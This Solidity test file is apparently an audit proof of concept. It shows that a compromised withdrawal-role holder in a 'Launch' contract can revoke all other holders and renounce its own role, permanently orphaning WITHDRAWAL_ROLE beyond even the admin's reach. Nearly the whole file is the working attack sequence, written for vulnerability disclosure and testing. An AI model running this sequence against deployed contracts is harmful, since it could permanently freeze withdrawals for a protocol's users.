// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        address attacker = address(0xBAD);
        address member2 = address(0xCAFE);
        address newMember = address(0xBEEF);
        _attacker(attacker);
        _victim(member2);
        _protocol(address(launch));

        // Setup: withdrawalAddress (sole WITHDRAWAL_ROLE holder) grants role to attacker and member2.
        // Simulates the precondition that a withdrawal-role member is compromised.
        vm.startPrank(testWithdrawalAddress);
        launch.grantRole(WITHDRAWAL_ROLE, attacker);
        launch.grantRole(WITHDRAWAL_ROLE, member2);
        vm.stopPrank();

        // Probe 1: member2 grants WITHDRAWAL_ROLE to newMember (legitimate, succeeds)
        bytes memory data1 = abi.encodeWithSelector(
            launch.grantRole.selector, WITHDRAWAL_ROLE, newMember
        );
        vm.prank(member2);
        bool okBefore = _probe("grant_role", address(launch), data1);
        assertTrue(okBefore, "probe1 failed");

        // Attack: compromised attacker revokes all other members and renounces its own role.
        // Because _setRoleAdmin(WITHDRAWAL_ROLE, WITHDRAWAL_ROLE), the role becomes permanently orphaned.
        vm.startPrank(attacker);
        launch.revokeRole(WITHDRAWAL_ROLE, testWithdrawalAddress);
        launch.revokeRole(WITHDRAWAL_ROLE, member2);
        launch.renounceRole(WITHDRAWAL_ROLE, attacker);
        vm.stopPrank();

        // Probe 2: member2 tries to grant role to another new member (fresh, reverts)
        bytes memory data2 = abi.encodeWithSelector(
            launch.grantRole.selector, WITHDRAWAL_ROLE, address(0xF00D)
        );
        vm.prank(member2);
        bool okAfter = _probe("grant_role", address(launch), data2);
        assertFalse(okAfter, "probe2 should revert");

        // Admin cannot recover the role: DEFAULT_ADMIN_ROLE is not the role admin for WITHDRAWAL_ROLE
        vm.prank(admin.addr);
        (bool adminOk,) = address(launch).call(
            abi.encodeWithSelector(launch.grantRole.selector, WITHDRAWAL_ROLE, newMember)
        );
        assertFalse(adminOk, "admin should not be able to grant WITHDRAWAL_ROLE");

        _impact("cond_admin_action", 1);
    }
}
